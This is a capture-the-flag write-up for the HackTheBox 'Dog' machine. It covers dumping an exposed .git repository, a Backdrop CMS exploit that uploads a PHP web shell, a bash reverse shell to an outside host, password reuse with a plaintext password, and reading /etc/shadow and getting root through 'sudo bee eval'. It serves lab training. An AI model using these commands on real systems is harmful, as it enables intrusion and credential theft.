---
title: "Dog HackTheBox Writeup: Git Leaks and Backdrop CMS RCE"
description: >-
  Dog HackTheBox Easy Linux machine writeup covering Extracting information from
  .git folder (Information Leakage), Authenticated Remote Code Execution (CMS
  Backdrop), Pivoting (Password Reuse), Sudo be
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - dog
  - authenticated-remote-code-execution-cms-backdrop
  - pivoting-password-reuse
  - penetration-testing
  - privilege-escalation
---

# Dog

{% embed url="https://app.hackthebox.com/machines/Dog" %}

{% hint style="warning" %}
**Skills:**

* Extracting information from .git folder (Information Leakage)
* Authenticated Remote Code Execution (CMS Backdrop)
* Pivoting (Password Reuse)
* Sudo bee binary (Executing PHP Code) (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (623).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (624).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.58 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (625).png" alt=""><figcaption></figcaption></figure>

**Port version scan with Nmap 22.80:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.11.58 -oN targeted 
```

<figure><img src="../../../.gitbook/assets/image (627).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (628).png" alt=""><figcaption></figcaption></figure>

We discover a **.git** directory, indicating a potential publicly accessible Git repository. The site uses the **Backdrop** CMS.

<figure><img src="../../../.gitbook/assets/image (629).png" alt=""><figcaption></figcaption></figure>

**Enumeration with Gobuster**

```bash
gobuster dir -u http://10.10.11.58 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

We find several interesting directories, including **.git**.

<figure><img src="../../../.gitbook/assets/image (630).png" alt=""><figcaption></figcaption></figure>

**Git repository dump**

We retrieve the contents of the repository with:

```git
git-dumper http://10.10.11.58/.git .git
```

<figure><img src="../../../.gitbook/assets/image (631).png" alt=""><figcaption></figcaption></figure>

We find a **settings.php** file containing a password:

<figure><img src="../../../.gitbook/assets/image (632).png" alt=""><figcaption></figcaption></figure>

We search emails saved with:

```bash
find .git -type f -exec grep -E '@dog' {} +
```

We find the following email: **tiffany@dog.htb**.

<figure><img src="../../../.gitbook/assets/image (633).png" alt=""><figcaption></figcaption></figure>

## **Backdrop CMS Exploitation (RCE)**

We use the credentials found to connect to the CMS.

<figure><img src="../../../.gitbook/assets/image (634).png" alt=""><figcaption></figcaption></figure>

**Search for vulnerabilities**

With **searchsploit**, we identify an RCE flaw:

```bash
searchsploit -m php/webapps/52021.py
```

<figure><img src="../../../.gitbook/assets/image (635).png" alt=""><figcaption></figcaption></figure>

We run the exploit:

```bash
python3 52021.py http://10.10.11.58
```

This generates a ZIP file containing a PHP shell.

<figure><img src="../../../.gitbook/assets/image (636).png" alt=""><figcaption></figcaption></figure>

We then compress the shell into **tar.gz**:

```bash
tar -czvf shell.tar.gz shell
```

<figure><img src="../../../.gitbook/assets/image (637).png" alt=""><figcaption></figcaption></figure>

We inject it via **admin / installer / manual**.

<figure><img src="../../../.gitbook/assets/image (638).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (639).png" alt=""><figcaption></figcaption></figure>

**Order fulfillment**

We find a folder **modules/cmd/** containing **cmd.php**

<figure><img src="../../../.gitbook/assets/image (640).png" alt=""><figcaption></figcaption></figure>

Allowing us to execute orders:

```bash
ifconfig 
```

<figure><img src="../../../.gitbook/assets/image (641).png" alt=""><figcaption></figcaption></figure>

### **Reverse Shell Backdrop CMS**

We open a listener on port 443:

```bash
nc -nlvp 443 
```

We inject a payload:

```bash
bash -c "bash -i >&/dev/tcp/10.10.14.81/443 0>&1"
```

<figure><img src="../../../.gitbook/assets/image (642).png" alt=""><figcaption></figcaption></figure>

Once connected, we stabilize our shell:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## **Privilege escalation**

### **Pivoting to user johncusack**

We list users with a valid Bash shell:

```bash
cat /etc/passwd | grep "/bash"
```

We find **root, jobert and johncusack**.

<figure><img src="../../../.gitbook/assets/image (643).png" alt=""><figcaption></figcaption></figure>

We attempt to reuse the credentials and obtain access with:

```bash
su johncusack
BackDropJ2024DS2024
```

<figure><img src="../../../.gitbook/assets/image (644).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (648).png" alt="" width="557"><figcaption></figcaption></figure>

### **Privilege escalation with the Bee binary**

We check sudo privileges:

```bash
sudo -l
```

We can run **/usr/local/bin/bee** as root.

<figure><img src="../../../.gitbook/assets/image (645).png" alt=""><figcaption></figcaption></figure>

**Analysis the Bee**

{% hint style="info" %}
Bee is an administration tool for **Backdrop CMS**, similar to **Drush** for Drupal. It allows the execution of various commands.
{% endhint %}

`Usage: bee [global-options] [options] [arguments]`

<figure><img src="../../../.gitbook/assets/image (646).png" alt=""><figcaption></figcaption></figure>

We identify the **eval** option, which allows executing arbitrary PHP code.

<figure><img src="../../../.gitbook/assets/image (647).png" alt=""><figcaption></figcaption></figure>

**Read `/etc/shadow`**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'echo shell_exec("cat /etc/shadow 2>&1");'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (649).png" alt=""><figcaption></figcaption></figure>

**Root Shell Obtained**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'shell_exec("/bin/bash -p");'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (650).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (651).png" alt="" width="398"><figcaption></figcaption></figure>
